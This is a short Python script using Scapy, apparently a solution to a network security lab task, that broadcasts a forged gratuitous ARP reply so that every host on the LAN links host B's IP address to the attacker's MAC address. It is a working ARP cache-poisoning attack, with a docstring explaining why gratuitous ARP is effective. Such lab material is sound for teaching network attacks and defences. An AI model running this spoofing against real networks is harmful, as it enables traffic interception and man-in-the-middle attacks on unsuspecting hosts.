"""
Task 1.C -- ARP Cache Poisoning via Gratuitous ARP

Run from Host M. Broadcasts a gratuitous ARP packet to the entire LAN
(destination MAC ff:ff:ff:ff:ff:ff) instead of targeting Host A
specifically.

Gratuitous ARP is normally used legitimately by a host to announce or
correct its own address on a network -- which makes it an effective
attack vector, since any listening host may update its cache in
response, not just one deliberately targeted machine.
"""

from scapy.all import *

arp_pkt = ARP()
arp_pkt.op = 2                          # still uses the "reply" op code
arp_pkt.hwsrc = "02:42:0a:09:00:69"      # M's real MAC (attacker)
arp_pkt.psrc = "10.9.0.6"                # B's IP (the lie)
arp_pkt.pdst = "10.9.0.6"                # gratuitous: pdst = psrc (self-referential)
arp_pkt.hwdst = "ff:ff:ff:ff:ff:ff"      # broadcast MAC -- sent to EVERYONE

ether_pkt = Ether()
ether_pkt.dst = "ff:ff:ff:ff:ff:ff"      # broadcast at Ethernet layer too
pkt = ether_pkt / arp_pkt
sendp(pkt)

print("Gratuitous ARP spoof sent.")
